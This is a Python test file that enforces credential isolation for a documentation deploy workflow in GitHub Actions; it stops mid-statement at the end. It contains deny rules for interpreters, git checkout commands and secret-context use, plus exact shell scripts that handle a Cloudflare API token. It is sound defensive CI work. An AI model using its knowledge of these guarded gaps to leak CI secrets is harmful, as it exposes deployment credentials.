"""Isolation tests for the developer documentation's deploy workflow (.github/workflows/docs-deploy.yml).

Step DD.5 of docs/DEVELOPER_DOCS_PLAN.md, Section 8.6 ("CI check"): deployment credentials are never
reachable from pull-request verification, and the deploy jobs run nothing from the repository but a
locked Wrangler on bytes that passed the checks. The tests read every file under .github/workflows/
and .github/actions/ with the line reader of scripts/test_ci_cache_workflows.py (standard library only;
it reads the scalar, flow, block and quoted forms of on:) and assert the ten rules of Section 8.6:

   1 the strings docs-prod, CLOUDFLARE_API_TOKEN, CLOUDFLARE_ACCOUNT_ID and CLOUDFLARE_PAGES_PROJECT
     occur in docs-deploy.yml only, except the two exact env lines of PROTECTED_LINE_EXCEPTIONS with which
     marketing-deploy.yml maps its own secrets to Wrangler's names (R07 of the marketing website plan;
     scripts/test_deploy_isolation.py counts and places them);
   2 no environment: key outside docs-deploy.yml but marketing-deploy.yml's marketing-prod
     (ENVIRONMENT_ALLOWLIST), and none anywhere with an expression value or the name:/url: object form;
   3 docs-deploy.yml's on: is exactly workflow_dispatch, docs-site-gates.yml's exactly workflow_call;
   4 docs-deploy.yml has permissions: {} at the top and a permissions block in every job; contents:
     write only in attach-artefact, actions: read only in quickstart-evidence, no other write;
   5 exactly deploy-preview and deploy-production declare an environment, the literal docs-prod, with
     the exact if: of the plan, and they need guard, build and quickstart-evidence (deploy-production
     also check-preview); build needs guard and gates, and gates calls docs-site-gates.yml with
     guard's outputs;
   6 the deploy jobs' steps are exactly the allowlist (checkout of the workflow's own commit, sparse to
     docs-site/deploy; setup-node from its .nvmrc; npm ci --ignore-scripts there; the download of this
     run's docs-dist; an inline shell check and unpack; the first deploy's Cloudflare API check, an
     exact inline curl and jq script that runs only with inputs.first_deploy and has exactly three env
     keys; the Wrangler command with exactly six env keys), with no interpreter running a repository
     path, no local action and no cache;
   7 secrets: only secrets.CLOUDFLARE_API_TOKEN and secrets.CLOUDFLARE_ACCOUNT_ID, each once in the
     env of the first-deploy check step and of the deploy step of each deploy job; nothing else in
     docs-deploy.yml, nothing in docs-site-gates.yml, and no secrets key on verify.yml's call of the
     gates; and the first_deploy input is a boolean that defaults to false;
   8 no ${{ inputs. or ${{ github.event.inputs. expression inside any run: of docs-deploy.yml (or of
     docs-site-gates.yml);
   9 no download step with run-id, github-token or repository; every checkout of the two files sets
     persist-credentials: false and checks out only guard's outputs or github.sha (the gates: the
     docs_commit input or github.sha), never a pull request's head;
  10 every remote uses: of the two files is pinned by a full 40-character commit SHA.
Each rule has a violating fixture (a mutation of the committed file) that must fail; the committed
workflows must pass. verify.yml's checks job runs this file with the other scripts/ tests
(python3 -m unittest discover -s scripts -p 'test_*.py'), so a pull request that breaks the isolation
fails before it can merge.
"""
import re
import unittest
from pathlib import Path

import test_ci_cache_workflows as reader

ROOT = Path(__file__).resolve().parent.parent
GITHUB = ROOT / '.github'
DEPLOY = 'docs-deploy.yml'
GATES = 'docs-site-gates.yml'
DEPLOY_JOBS = ('deploy-preview', 'deploy-production')
DEPLOY_CONDITION = ("github.event_name == 'workflow_dispatch' && github.ref == 'refs/heads/main' "
                    "&& github.repository == 'Lord-Lava/hookrelay'")
PROTECTED_STRINGS = ('docs-prod', 'CLOUDFLARE_API_TOKEN', 'CLOUDFLARE_ACCOUNT_ID', 'CLOUDFLARE_PAGES_PROJECT')
# Workflow file -> environment names it may declare outside docs-deploy.yml: the marketing site's deploy
# (MW.5; R07), whose jobs scripts/test_deploy_isolation.py checks against its own table.
ENVIRONMENT_ALLOWLIST: dict[str, set[str]] = {'marketing-deploy.yml': {'marketing-prod'}}
# Workflow file -> the exact lines in which it may name a protected string: marketing-deploy.yml maps its
# own secrets to Wrangler's variable names in the env of its token steps (R07), and nothing else; any
# other occurrence, a comment or the docs secrets included, is still a violation.
PROTECTED_LINE_EXCEPTIONS: dict[str, set[str]] = {'marketing-deploy.yml': {
    '          CLOUDFLARE_API_TOKEN: ${{ secrets.MARKETING_CF_API_TOKEN }}',
    '          CLOUDFLARE_ACCOUNT_ID: ${{ secrets.MARKETING_CF_ACCOUNT_ID }}',
}}
PINNED = re.compile(r'[A-Za-z0-9_.-]+/[A-Za-z0-9_.-]+(?:/[A-Za-z0-9_./-]+)?@[0-9a-f]{40}')
WRANGLER = '"$GITHUB_WORKSPACE/docs-site/deploy/node_modules/.bin/wrangler"'
DEPLOY_COMMAND = (WRANGLER + ' pages deploy "$SITE_DIR" --project-name "$CLOUDFLARE_PAGES_PROJECT" '
                  '--branch {branch} --commit-hash "$DOCS_SHA"')
DEPLOY_BRANCHES = {'deploy-preview': 'release-check', 'deploy-production': 'main'}
DEPLOY_ENV = {
    'CLOUDFLARE_API_TOKEN': '${{ secrets.CLOUDFLARE_API_TOKEN }}',
    'CLOUDFLARE_ACCOUNT_ID': '${{ secrets.CLOUDFLARE_ACCOUNT_ID }}',
    'CLOUDFLARE_PAGES_PROJECT': '${{ vars.CLOUDFLARE_PAGES_PROJECT }}',
    'WRANGLER_SEND_METRICS': "'false'",
    'SITE_DIR': '${{ runner.temp }}/docs-site',
    'DOCS_SHA': '${{ needs.guard.outputs.docs_sha }}',
}
SECRET_LINES = {f'          {name}: {DEPLOY_ENV[name]}' for name in ('CLOUDFLARE_API_TOKEN', 'CLOUDFLARE_ACCOUNT_ID')}
DEPLOY_CHECKOUT = {'ref': '${{ github.sha }}', 'sparse-checkout': 'docs-site/deploy',
                   'sparse-checkout-cone-mode': 'false', 'persist-credentials': 'false'}
DEPLOY_SETUP_NODE = {'node-version-file': 'docs-site/deploy/.nvmrc', 'package-manager-cache': 'false'}
DEPLOY_DOWNLOAD = {'name': 'docs-dist', 'path': '${{ runner.temp }}/docs-dist'}
# Step 5 of both deploy jobs, exactly (security review H1: a filter of its text could be evaded).
DEPLOY_UNPACK_SCRIPT = 'set -euo pipefail\narchive="$RUNNER_TEMP/docs-dist/docs-dist.tar"\nsite="$RUNNER_TEMP/docs-site"\n[[ $DIST_SHA256 =~ ^[0-9a-f]{64}$ ]] && [ "$(sha256sum "$archive" | cut -d\' \' -f1)" = "$DIST_SHA256" ] \\\n|| { echo "::error::the upload does not have the SHA-256 that the build job recorded"; exit 1; }\n# The listings are read whole before grep: a grep -q that stops early would kill tar with\n# SIGPIPE, and pipefail would then skip the refusal (security re-review N3).\nentries=$(tar -tvf "$archive")\nif grep -qv \'^[-d]\' <<<"$entries"; then echo "::error::the upload holds an entry that is neither a file nor a directory"; exit 1; fi\nnames=$(tar -tf "$archive")\nif grep -Eq \'^/|(^|/)\\.\\.(/|$)\' <<<"$names"; then echo "::error::the upload holds a path outside its tree"; exit 1; fi\nmkdir "$site"\ntar -xf "$archive" -C "$site" --no-same-owner --no-same-permissions\nforbidden=$( (find "$site" \\( -name _worker.js -o -name _routes.json -o -name \'wrangler.*\' -o -name .npmrc -o -name _redirects -o -type l \\) -print; \\\nfind "$site" -mindepth 1 -maxdepth 1 -name functions -print) | sort)\nif [ -n "$forbidden" ]; then echo "::error::the upload holds server code or configuration: $forbidden"; exit 1; fi'
_DEPLOY_COMMON_NAMES = [None, None, 'Install the locked Wrangler without lifecycle scripts', None,
                        "Check the upload's SHA-256, unpack it into an empty directory and refuse server code"]
# Step 6 of both deploy jobs, exactly: the first deploy's read-only Cloudflare API check (curl and jq,
# no repository code beside the token, nothing of an answer printed but a status and counts).
FIRST_DEPLOY_CHECK_NAME = 'First deploy only, check through the Cloudflare API that production has no deployment'
FIRST_DEPLOY_CHECK_ENV = {name: DEPLOY_ENV[name] for name in ('CLOUDFLARE_API_TOKEN', 'CLOUDFLARE_ACCOUNT_ID', 'CLOUDFLARE_PAGES_PROJECT')}
FIRST_DEPLOY_CHECK_SCRIPT = 'set -euo pipefail\nfail() { echo "::error::first deploy: $1"; exit 1; }\n[ -n "$CLOUDFLARE_API_TOKEN" ] || fail \'no API token\'\n[[ $CLOUDFLARE_ACCOUNT_ID =~ ^[0-9a-f]{32}$ ]] || fail \'the account ID is not 32 lower-case hexadecimal characters\'\n[[ $CLOUDFLARE_PAGES_PROJECT =~ ^[a-z0-9][a-z0-9-]{0,57}$ ]] || fail \'the project name is not a Pages project name\'\napi="https://api.cloudflare.com/client/v4/accounts/$CLOUDFLARE_ACCOUNT_ID/pages/projects/$CLOUDFLARE_PAGES_PROJECT"\nbody=$(mktemp)\ntrap \'rm -f "$body"\' EXIT\n# jq without ~/.jq, on exactly one JSON document of the answer.\njson() { HOME=/nonexistent jq --slurp "$@" "$body" 2> /dev/null; }\n# One authenticated GET, without ~/.curlrc. The token is passed in a header read from a file\n# descriptor, never on a command line, and nothing of an answer is printed but its status and counts.\nget() {\nlocal status\nstatus=$(curl --disable --silent --proto \'=https\' --max-redirs 0 --max-time 30 --max-filesize 1048576 \\\n--header @<(printf \'Authorization: Bearer %s\\n\' "$CLOUDFLARE_API_TOKEN") \\\n--output "$body" --write-out \'%{http_code}\' "$api$1") || fail "the Cloudflare API request $2 failed (curl exit $?)"\n[ "$status" = 200 ] || fail "the Cloudflare API answered HTTP $status to $2"\njson -e \'length == 1 and (.[0] | type == "object" and .success == true and (.errors | type == "array" and length == 0))\' > /dev/null \\\n|| fail "the Cloudflare API\'s answer to $2 is not a successful JSON envelope"\n}\nget \'\' \'the project request\'\n# shellcheck disable=SC2016 # $name is a jq variable of the single-quoted jq program\njson -e --arg name "$CLOUDFLARE_PAGES_PROJECT" \'.[0].result | type == "object" and .name == $name\nand .production_branch == "main" and .source == null and .canonical_deployment == null\' > /dev/null \\\n|| fail \'the project is not the configured Direct Upload project with the production branch main and no production deployment\'\n# Every deployment, unfiltered, so that result_info.total_count counts the same list as result.\nget \'/deployments\' \'the deployments request\'\n# shellcheck disable=SC2016 # $items, $info and $name are jq variables of the single-quoted jq program\ncounts=$(json -er --arg name "$CLOUDFLARE_PAGES_PROJECT" \'.[0].result as $items | .[0].result_info as $info\n| if ($items | type) == "array" and ($info | type) == "object" and ($info.total_count | type) == "number"\nand $info.total_count == ($items | length)\nand all($items[]; type == "object" and .project_name == $name and (.environment == "production" or .environment == "preview"))\nthen "\\([$items[] | select(.environment == "production")] | length) \\([$items[] | select(.environment == "preview")] | length)"\nelse error("unexpected") end\') && [[ $counts =~ ^[0-9]+\\ [0-9]+$ ]] \\\n|| fail \'the deployments answer is malformed, incomplete (paginated) or for another project\'\nread -r production preview <<<"$counts"\n[ "$production" = 0 ] || fail "the project already has $production production deployment(s); a first deploy is refused"\necho "first deploy: the configured Direct Upload project (production branch main) has no production deployment; $preview preview deployment(s) ignored"'
FIRST_DEPLOY_INPUT = ['      first_deploy:', "        description: 'First deploy only: no previous versions.json, checked through the Cloudflare API'",
                      '        required: false', '        type: boolean', '        default: false']
DEPLOY_STEP_NAMES = {
    'deploy-preview': _DEPLOY_COMMON_NAMES + [FIRST_DEPLOY_CHECK_NAME, 'Deploy the upload to the preview branch release-check'],
    'deploy-production': _DEPLOY_COMMON_NAMES + [FIRST_DEPLOY_CHECK_NAME, 'Deploy the upload to the production branch main'],
}
GATES_JOBS = ['docs-site', 'docs-site-samples', 'docs-site-e2e', 'docs-site-deploy-tools']
GIT_CHECKOUT = re.compile(r'\bgit\b[^\n;&|]*?(?:\s-C\b|\b(?:checkout|switch|reset|restore|worktree|fetch|pull|stash|clone)\b)')
DEPLOY_JOB_KEYS = {'needs', 'if', 'runs-on', 'timeout-minutes', 'environment', 'permissions', 'steps'}
# An inline shell step of a deploy job may run the shell's tools, never an interpreter or a repository path.
INTERPRETER = re.compile(r'\b(?:node|npm|npx|pnpm|yarn|python3?|perl|ruby|bash|sh|zsh|deno|bun)\b|\./|scripts/|\$GITHUB_WORKSPACE|docs-site/')
CHECKOUT_REFS = {
    DEPLOY: {'${{ github.sha }}', '${{ needs.guard.outputs.docs_sha }}', '${{ needs.guard.outputs.release_sha }}'},
    GATES: {'${{ inputs.docs_commit || github.sha }}'},
}
# The post-deploy check jobs run the checker of the workflow's own commit, so that a reviewed fix to it
# also reaches a release tagged before it (docs-deploy run 49562291141).
CHECKER_CHECKOUT = {'ref': '${{ github.sha }}', 'path': 'workflow-checker', 'sparse-checkout': 'docs-site',
                    'sparse-checkout-cone-mode': 'false', 'persist-credentials': 'false'}
CHECKER = 'node "$GITHUB_WORKSPACE/workflow-checker/docs-site/scripts/check-deployment.ts"'
CHECK_JOBS = ('check-preview', 'check-production')
WRITE_PERMISSIONS = {('attach-artefact', 'contents')}
READ_PERMISSIONS = {'contents', 'actions'}


def code_lines(text):
    """The lines of a workflow without comment lines and trailing comments."""
    lines = []
    for line in text.splitlines():
        if line.lstrip().startswith('#'):
            continue
        lines.append(re.sub(r'\s+#\s.*$', '', line))
    return lines


def raw_secret_expressions(text):
    """Every expression of the raw text (comments and block scalars included, across lines) that uses
    the secrets context, and every secrets: key (security re-review N2)."""
    expressions = [' '.join(expression.split()) for expression in re.findall(r'\$\{\{(.*?)\}\}', text, re.S)]
    found = [expression for expression in expressions if re.search(r'\bsecrets\b', expression, re.I)]
    return found + ['secrets:' for _ in re.findall(r'(?im)^\s*secrets\s*:', text)]


def uses_secrets(text):
    """Whether text uses the secrets context (inside an expression) or has a secrets: key."""
    expressions = ' '.join(re.findall(r'\$\{\{(.*?)\}\}', text))
    # Contexts are case-insensitive in GitHub's expressions (SECRETS.x, Secrets[...]).
    return bool(re.search(r'\bsecrets\b', expressions, re.I) or re.search(r'(?im)^\s*secrets\s*:', text))


FLOW_SEQUENCE_KEYS = {'needs', 'branches', 'tags', 'browser', 'shard'}
BLOCK_SCALAR_KEYS = {'run', 'path', 'scan-args'}
FLOW_ITEM = re.compile(r"[A-Za-z0-9_.-]+|'[^'\\]*'")
KEY_LINE = re.compile(r'([A-Za-z0-9_-]+):(?: (.*))?')
QUOTED_KEY = re.compile(r"""(?:"[^"]*"|'[^']*')\s*:""")
PLAIN_ITEM = re.compile(r"[A-Za-z0-9_.@/${}() |&=!'-]+")


def flow_items_problem(items):
    return any(item and not FLOW_ITEM.fullmatch(item) for item in (part.strip() for part in items.split(',')))


def canonical_problems(name, text):
    """The lines of a workflow outside the YAML subset that the line reader reads correctly.

    Security review H1 and M1: the reader would misread a quoted key, a flow mapping, a folded or
    chomped scalar, an anchor, alias or tag, an escape in a double-quoted scalar, a '-' alone on its
    line, a tab, an indentation off the two-space grid or a continuation line, so each one fails here
    instead (fail closed). Literal block scalars ('|', '|-') are skipped as content; a flow sequence
    is allowed for FLOW_SEQUENCE_KEYS only, with plain or single-quoted items."""
    problems = []
    block = None
    flow = False
    parent = None
    for number, line in enumerate(text.splitlines(), start=1):
        where = f'{name}:{number}'
        if '\t' in line:
            problems.append(f'{where}: a tab')
            continue
        indent = len(line) - len(line.lstrip(' '))
        if block is not None:
            if not line.strip() or indent > block:
                continue
            block = None
        stripped = line.strip()
        if not stripped or stripped.startswith('#'):
            continue
        if flow:
            items = reader._strip_comment(stripped)
            flow = not items.endswith(']')
            if flow_items_problem(items.rstrip(']')):
                problems.append(f'{where}: a flow sequence item outside the subset')
            continue
        if indent % 2:
            problems.append(f'{where}: an indentation off the two-space grid')
        body, column = line[indent:].rstrip(), indent
        if body == '-' or body.startswith('- -'):
            problems.append(f"{where}: a '-' alone on its line")
            continue
        item = body.startswith('- ')
        if item:
            body, column = body[2:], indent + 2
        if QUOTED_KEY.match(body):
            problems.append(f'{where}: a quoted key')
            continue
        match = KEY_LINE.fullmatch(body)
        if match is None:
            if item and PLAIN_ITEM.fullmatch(reader._strip_comment(body)):
                if parent is not None and indent <= parent:
                    problems.append(f"{where}: a list item at its parent key's indentation")
                parent = None
                continue
            problems.append(f'{where}: not a key: value line')
            continue
        key, value = match.group(1), reader._strip_comment(match.group(2) or '')
        if parent is not None and item and indent <= parent:
            problems.append(f"{where}: a list item at its parent key's indentation")
        parent = column if value == '' else None
        if value in ('|', '|-'):
            block = column
            if key not in BLOCK_SCALAR_KEYS:
                problems.append(f'{where}: a block scalar for {key} (only {sorted(BLOCK_SCALAR_KEYS)} take one)')
        elif value.startswith(('>', '|')):
            problems.append(f'{where}: a folded block scalar or a block indicator other than | and |-')
        elif value[:1] in ('&', '*', '!'):
            problems.append(f'{where}: an anchor, alias or tag')
        elif value.startswith('{'):
            if not (key == 'permissions' and value == '{}'):
                problems.append(f'{where}: a flow mapping')
        elif value.startswith('['):
            if key not in FLOW_SEQUENCE_KEYS:
                problems.append(f'{where}: a flow sequence for {key}')
            flow = not value.endswith(']')
            if flow_items_problem(value[1:].rstrip(']')):
                problems.append(f'{where}: a flow sequence item outside the subset')
        elif value.startswith('"') and ('\\' in value or not value.endswith('"')):
            problems.append(f'{where}: a backslash escape or an unterminated double-quoted scalar')
        elif value.startswith("'") and not value.endswith("'"):
            problems.append(f'{where}: an unterminated single-quoted scalar')
        elif '${{' in value and '}}' not in value:
            problems.append(f'{where}: an expression that continues on the next line')
    return problems


def environment_problems(name, workflow):
    problems = []
    for job in workflow.jobs.values():
        if 'environment' not in job.fields:
            continue
        value = job.fields['environment']
        label = f'{name}: {job.name}'
        if value == '' or value.startswith('{'):
            problems.append(f'{label}: environment uses the name:/url: object form')
        elif '${{' in value:
            problems.append(f'{label}: environment has an expression value {value}')
        elif name != DEPLOY and value not in ENVIRONMENT_ALLOWLIST.get(name, set()):
            problems.append(f'{label}: environment {value} outside {DEPLOY}')
    return problems


def deploy_job_problems(job):
    """Rule 6 for one deploy job."""
    label = f'{DEPLOY}: {job.name}'
    problems = []
    extra = set(job.fields) - DEPLOY_JOB_KEYS
    if extra:
        problems.append(f'{label}: job keys {sorted(extra)} outside the allowlist')
    for key, value in job.fields.items():
        if '${{' in value:
            problems.append(f'{label}: an expression in a deploy job field {key}')
    for number, step in enumerate(job.steps, start=1):
        if '${{' in step.fields.get('name', ''):
            problems.append(f'{label}: an expression in a deploy job step name (step {number})')
    names = [step.fields.get('name') for step in job.steps]
    if names != DEPLOY_STEP_NAMES[job.name]:
        problems.append(f'{label}: step names are not exactly the committed ones: {names}')
    if job.fields.get('runs-on') != 'ubuntu-24.04':
        problems.append(f'{label}: runs-on is not ubuntu-24.04 (a GitHub-hosted runner)')
    steps = job.steps
    if len(steps) != 7:
        return problems + [f'{label}: {len(steps)} steps, the allowlist has exactly 7']
    checkout, setup, install, download, unpack, first, deploy = steps

    def expect(step, number, uses, with_, fields=('uses', 'with')):
        if not step.uses.startswith(f'{uses}@') or step.run or step.maps['with'] != with_ or step.maps['env'] \
                or set(step.fields) - set(fields) - {'name'}:
            problems.append(f'{label}: step {number} is not exactly {uses} with {with_}')

    expect(checkout, 1, 'actions/checkout', DEPLOY_CHECKOUT)
    expect(setup, 2, 'actions/setup-node', DEPLOY_SETUP_NODE)
    expect(download, 4, 'actions/download-artifact', DEPLOY_DOWNLOAD)
    if install.uses or install.run != 'npm ci --ignore-scripts' or install.fields.get('working-directory') != 'docs-site/deploy' \
            or install.maps['env'] != {'NPM_CONFIG_USERCONFIG': '/dev/null'} or install.maps['with'] \
            or set(install.fields) - {'name', 'working-directory'}:
        problems.append(f'{label}: step 3 is not exactly npm ci --ignore-scripts in docs-site/deploy with NPM_CONFIG_USERCONFIG=/dev/null')
    if unpack.uses or not unpack.run or set(unpack.fields) - {'name'} or unpack.maps['with'] \
            or unpack.maps['env'] != {'DIST_SHA256': '${{ needs.build.outputs.dist_sha256 }}'}:
        problems.append(f'{label}: step 5 is not an inline shell step with exactly DIST_SHA256 in its env')
    elif INTERPRETER.search(unpack.run):
        problems.append(f'{label}: step 5 runs an interpreter or a repository path: {INTERPRETER.search(unpack.run).group(0)}')
    elif unpack.run != DEPLOY_UNPACK_SCRIPT:
        problems.append(f'{label}: step 5 is not exactly the committed unpack script')
    if first.uses or set(first.fields) != {'name', 'if'} or first.fields.get('if') != 'inputs.first_deploy' \
            or first.maps['with'] or first.maps['env'] != FIRST_DEPLOY_CHECK_ENV:
        problems.append(f'{label}: step 6 is not an inline shell step with exactly if: inputs.first_deploy and the three Cloudflare env keys')
    elif INTERPRETER.search(first.run):
        problems.append(f'{label}: step 6 runs an interpreter or a repository path: {INTERPRETER.search(first.run).group(0)}')
    elif first.run != FIRST_DEPLOY_CHECK_SCRIPT:
        problems.append(f'{label}: step 6 is not exactly the committed first-deploy check')
    for name in ('GITHUB_ENV', 'GITHUB_PATH', 'GITHUB_OUTPUT', 'GITHUB_STEP_SUMMARY'):
        if name in '\n'.join(job.lines):
            problems.append(f'{label}: uses {name}, which would pass state to the deploy step')
    command = 'cd "$(mktemp -d)"\n' + DEPLOY_COMMAND.format(branch=DEPLOY_BRANCHES[job.name])
    if deploy.uses or deploy.run != command or set(deploy.fields) - {'name'} or deploy.maps['with']:
        problems.append(f'{label}: step 7 is not exactly the Wrangler command from an empty working directory')
    if deploy.maps['env'] != DEPLOY_ENV:
        problems.append(f'{label}: step 7 env is not exactly {sorted(DEPLOY_ENV)} with their values')
    return problems


def problems_of(texts):
    """Every violation of the ten rules in the workflow and action texts (file name -> text)."""
    problems = []
    workflows = {name: reader.Workflow(GITHUB / 'workflows' / name, text)
                 for name, text in texts.items() if name.endswith(('.yml', '.yaml')) and not name.startswith('actions/')}
    deploy, gates = workflows.get(DEPLOY), workflows.get(GATES)
    if deploy is None or gates is None:
        return [f'{DEPLOY} or {GATES} is missing']
    deploy_code = '\n'.join(code_lines(texts[DEPLOY]))

    # The canonical subset (every rule below relies on it)
    for name, text in texts.items():
        problems.extend(canonical_problems(name, text))

    top_level = [match.group(1) for line in texts[DEPLOY].splitlines() if (match := re.match(r'([A-Za-z0-9_-]+):', line))]
    if top_level != ['name', 'on', 'permissions', 'concurrency', 'jobs']:
        problems.append(f'{DEPLOY}: top-level keys {top_level}, expected exactly name, on, permissions, concurrency and jobs '
                        '(a workflow-level env or defaults would reach the deploy step)')

    # Tag safety (D-DD25): no other workflow starts or names the docs deploy outside its comments, by
    # its file name or its workflow name "Docs deploy" in any case, so a tag, a release or a Release run
    # never depends on Cloudflare. A numeric workflow ID cannot be recognised; the review of release.yml,
    # whose CODEOWNERS entry requires the maintainer, covers that.
    for name, text in texts.items():
        if name != DEPLOY and any(re.search(r'docs[-_ ]deploy', line, re.IGNORECASE) for line in code_lines(text)):
            problems.append(f'{name}: starts or names the docs deploy (docs-deploy.yml, "Docs deploy") outside a comment')

    # Rule 1
    for name, text in texts.items():
        exceptions = PROTECTED_LINE_EXCEPTIONS.get(name, set())
        rest = '\n'.join(line for line in text.splitlines() if line not in exceptions)
        for string in PROTECTED_STRINGS:
            if name != DEPLOY and string in rest:
                problems.append(f'{name}: names {string}, which only {DEPLOY} may')

    # Rule 2
    for name, workflow in workflows.items():
        problems.extend(environment_problems(name, workflow))

    # Rule 3
    if deploy.triggers != {'workflow_dispatch'}:
        problems.append(f'{DEPLOY}: on: is {sorted(deploy.triggers)}, expected exactly workflow_dispatch')
    if gates.triggers != {'workflow_call'}:
        problems.append(f'{GATES}: on: is {sorted(gates.triggers)}, expected exactly workflow_call')

    # Rule 4
    if deploy.permissions != {'(scalar)': '{}'}:
        problems.append(f'{DEPLOY}: the top-level permissions are not {{}}')
    for job in deploy.jobs.values():
        if '    permissions:' not in job.lines or not job.permissions:
            problems.append(f'{DEPLOY}: {job.name} has no permissions block')
        for scope, access in job.permissions.items():
            allowed = {'read'} | ({'write'} if (job.name, scope) in WRITE_PERMISSIONS else set())
            if access not in allowed or (access == 'read' and scope not in READ_PERMISSIONS):
                problems.append(f'{DEPLOY}: {job.name} has {scope}: {access}')
            if scope == 'actions' and job.name != 'quickstart-evidence':
                problems.append(f'{DEPLOY}: {job.name} has actions: {access}, only quickstart-evidence reads actions')
    if deploy.jobs.get('attach-artefact') is None or deploy.jobs['attach-artefact'].permissions != {'contents': 'write'}:
        problems.append(f'{DEPLOY}: attach-artefact must have exactly contents: write')

    # Rule 5
    declaring = sorted(job.name for job in deploy.jobs.values() if 'environment' in job.fields)
    if declaring != sorted(DEPLOY_JOBS):
        problems.append(f'{DEPLOY}: the jobs with an environment are {declaring}, expected {sorted(DEPLOY_JOBS)}')
    for name in DEPLOY_JOBS:
        job = deploy.jobs.get(name)
        if job is None:
            continue
        if job.fields.get('environment') != 'docs-prod':
            problems.append(f'{DEPLOY}: {name} environment is not the literal docs-prod')
        if job.condition != DEPLOY_CONDITION:
            problems.append(f'{DEPLOY}: {name} if: is not exactly the deploy condition')
        required = {'guard', 'build', 'quickstart-evidence'} | ({'check-preview'} if name == 'deploy-production' else set())
        if not required <= set(job.needs):
            problems.append(f'{DEPLOY}: {name} needs {sorted(job.needs)}, which lacks {sorted(required - set(job.needs))}')
    guard = deploy.jobs.get('guard')
    if guard is None or guard.condition != DEPLOY_CONDITION:
        problems.append(f'{DEPLOY}: guard if: is not exactly the deploy condition')
    build = deploy.jobs.get('build')
    if build is None or not {'guard', 'gates'} <= set(build.needs):
        problems.append(f'{DEPLOY}: build does not need guard and gates')
    gates_job = deploy.jobs.get('gates')
    gates_with = reader._mapping(reader._block(gates_job.lines, gates_job.lines.index('    with:'), 4), 6) \
        if gates_job is not None and '    with:' in gates_job.lines else {}
    if gates_job is None or gates_job.fields.get('uses') != f'./.github/workflows/{GATES}' \
            or gates_with != {'release_tag': '${{ needs.guard.outputs.release_tag }}', 'docs_commit': '${{ needs.guard.outputs.docs_sha }}'}:
        problems.append(f'{DEPLOY}: gates does not call {GATES} with guard\'s release_tag and docs_sha')
    evidence = deploy.jobs.get('quickstart-evidence')
    if evidence is None or evidence.permissions != {'actions': 'read'} or 'docs-site-quickstart' not in '\n'.join(evidence.lines):
        problems.append(f'{DEPLOY}: quickstart-evidence must read verify.yml\'s docs-site-quickstart with exactly actions: read')

    # Rule 6
    for name in DEPLOY_JOBS:
        if name in deploy.jobs:
            problems.extend(deploy_job_problems(deploy.jobs[name]))
    for job in deploy.jobs.values():
        if job.name not in DEPLOY_JOBS and 'wrangler' in '\n'.join(code_lines('\n'.join(job.lines))).lower():
            problems.append(f'{DEPLOY}: {job.name} mentions Wrangler; only the deploy jobs run it')

    # Rule 7
    secret_lines = [line for line in code_lines(texts[DEPLOY]) if uses_secrets(line)]
    if sorted(secret_lines) != sorted(list(SECRET_LINES) * 4):
        problems.append(f'{DEPLOY}: secrets are used outside the env of the two deploy jobs\' check and deploy steps: {secret_lines}')
    for name in DEPLOY_JOBS:
        job = deploy.jobs.get(name)
        if job is not None and job.steps:
            elsewhere = [step for step in job.steps[:-2] if uses_secrets(str(step.maps) + step.run + str(step.fields))]
            if elsewhere:
                problems.append(f'{DEPLOY}: {name} uses a secret outside its first-deploy check and deploy steps')
    dispatch = texts[DEPLOY].splitlines()
    start = dispatch.index(FIRST_DEPLOY_INPUT[0]) if FIRST_DEPLOY_INPUT[0] in dispatch else -1
    if start < 0 or dispatch[start:start + len(FIRST_DEPLOY_INPUT)] != FIRST_DEPLOY_INPUT \
            or sum(line.strip().startswith('first_deploy:') for line in dispatch) != 1:
        problems.append(f'{DEPLOY}: the first_deploy input is not exactly a boolean that defaults to false')
    if any(uses_secrets(line) for line in code_lines(texts[GATES])) or raw_secret_expressions(texts[GATES]):
        problems.append(f'{GATES}: secrets are used')
    expected_expressions = sorted(['secrets.CLOUDFLARE_API_TOKEN', 'secrets.CLOUDFLARE_ACCOUNT_ID'] * 4)
    if sorted(raw_secret_expressions(texts[DEPLOY])) != expected_expressions:
        problems.append(f'{DEPLOY}: secrets are used outside the two deploy steps (raw text: {sorted(raw_secret_expressions(texts[DEPLOY]))})')
    verify = workflows.get('verify.yml')
    if verify is not None and 'secrets' in verify.jobs.get('docs-site', reader.Job('docs-site', [])).fields:
        problems.append('verify.yml: docs-site passes secrets to the gates')

    # Rule 8
    for name in (DEPLOY, GATES):
        for job in workflows[name].jobs.values():
            for step in job.steps:
                if re.search(r'\$\{\{[^}]*\b(?:github\.event\.)?inputs\b', step.run, re.I):
                    problems.append(f'{name}: {job.name}: an inputs expression inside run:')

    # No expression inside any run:, no git command that changes the checkout, no step or job allowed
    # to fail, and the gates keep their four jobs without a condition (second confirmation review)
    for name in (DEPLOY, GATES):
        for job in workflows[name].jobs.values():
            if 'continue-on-error' in job.fields:
                problems.append(f'{name}: {job.name}: continue-on-error on the job')
            for step in job.steps:
                if '${{' in step.run:
                    problems.append(f'{name}: {job.name}: an expression inside run: (pass values through env)')
                if GIT_CHECKOUT.search(step.run):
                    problems.append(f'{name}: {job.name}: a git command that changes the checkout: {GIT_CHECKOUT.search(step.run).group(0)}')
                if 'continue-on-error' in step.fields:
                    problems.append(f'{name}: {job.name}: continue-on-error on a step')
    if list(gates.jobs) != GATES_JOBS or any('if' in job.fields for job in gates.jobs.values()):
        problems.append(f'{GATES}: the gates jobs are {list(gates.jobs)} (with conditions: '
                        f'{[job.name for job in gates.jobs.values() if "if" in job.fields]}), expected exactly {GATES_JOBS} without one')

    # Rule 9
    for name in (DEPLOY, GATES):
        for job in workflows[name].jobs.values():
            for step in job.steps:
                options = step.maps['with']
                if step.uses.lower().startswith('actions/download-artifact@') and {'run-id', 'github-token', 'repository'} & set(options):
                    problems.append(f'{name}: {job.name}: a download step reads another run or repository')
                if step.uses.lower().startswith('actions/checkout@'):
                    if options.get('persist-credentials') != 'false':
                        problems.append(f'{name}: {job.name}: a checkout without persist-credentials: false')
                    allowed = {'${{ github.sha }}'} if (name, job.name) == (GATES, 'docs-site-deploy-tools') else CHECKOUT_REFS[name]
                    if options.get('ref') not in allowed or 'repository' in options:
                        problems.append(f'{name}: {job.name}: a checkout of {options.get("ref")}')
    tools = gates.jobs.get('docs-site-deploy-tools')
    tool_refs = [step.maps['with'].get('ref') for step in (tools.steps if tools else []) if step.uses.startswith('actions/checkout@')]
    if tool_refs != ['${{ github.sha }}']:
        problems.append(f'{GATES}: docs-site-deploy-tools checks out {tool_refs}, not the workflow\'s own commit, '
